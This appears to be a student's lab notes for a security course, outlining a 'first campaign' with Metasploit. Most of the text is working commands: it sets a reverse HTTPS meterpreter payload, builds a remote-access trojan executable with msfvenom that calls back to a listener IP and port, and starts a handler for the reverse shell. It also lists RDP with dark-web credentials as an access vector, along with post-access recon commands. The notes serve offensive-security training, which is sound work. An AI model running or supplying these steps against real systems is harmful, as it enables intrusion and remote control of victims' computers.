Trevor Nugent
SEC - 335
First Campaign

# Phase Zero
msfconsole -q #Start console  
set payload window/meterpreter/reverse_https #Sets payload to a compatible reverse https so the rat uses less obvious traffic  
set lhost 10.0.17.23 #Telling it what IP to listen on  
set lport 14384 #Telling it what port to listen on  
msfvenom -p windows/meterpreter/reverse_https LHOST=10.0.17.23 LPORT=14384 -f exe -o ratPayload.exe  #Create the rat exe and tell it to look for the kali VMs ip & port  
use exploit/multi/handler #Basic handler 
exploit #Start, optionally -j for detached 

# Phase One

Access Vector: RDP, credentials found on dark web.  
Sessions: Displays ID, Name, Type, Information, and Connection for each session.  ID is a sequential ID assigned at session creation.  Name is a name for the session if it has been labeled.  Type is the meterpreter payload type.  Information displays the username and device connected.  Connection shows the source and target IP & port.  
Commands: sysinfo, getuid, whoami

# Phase Two

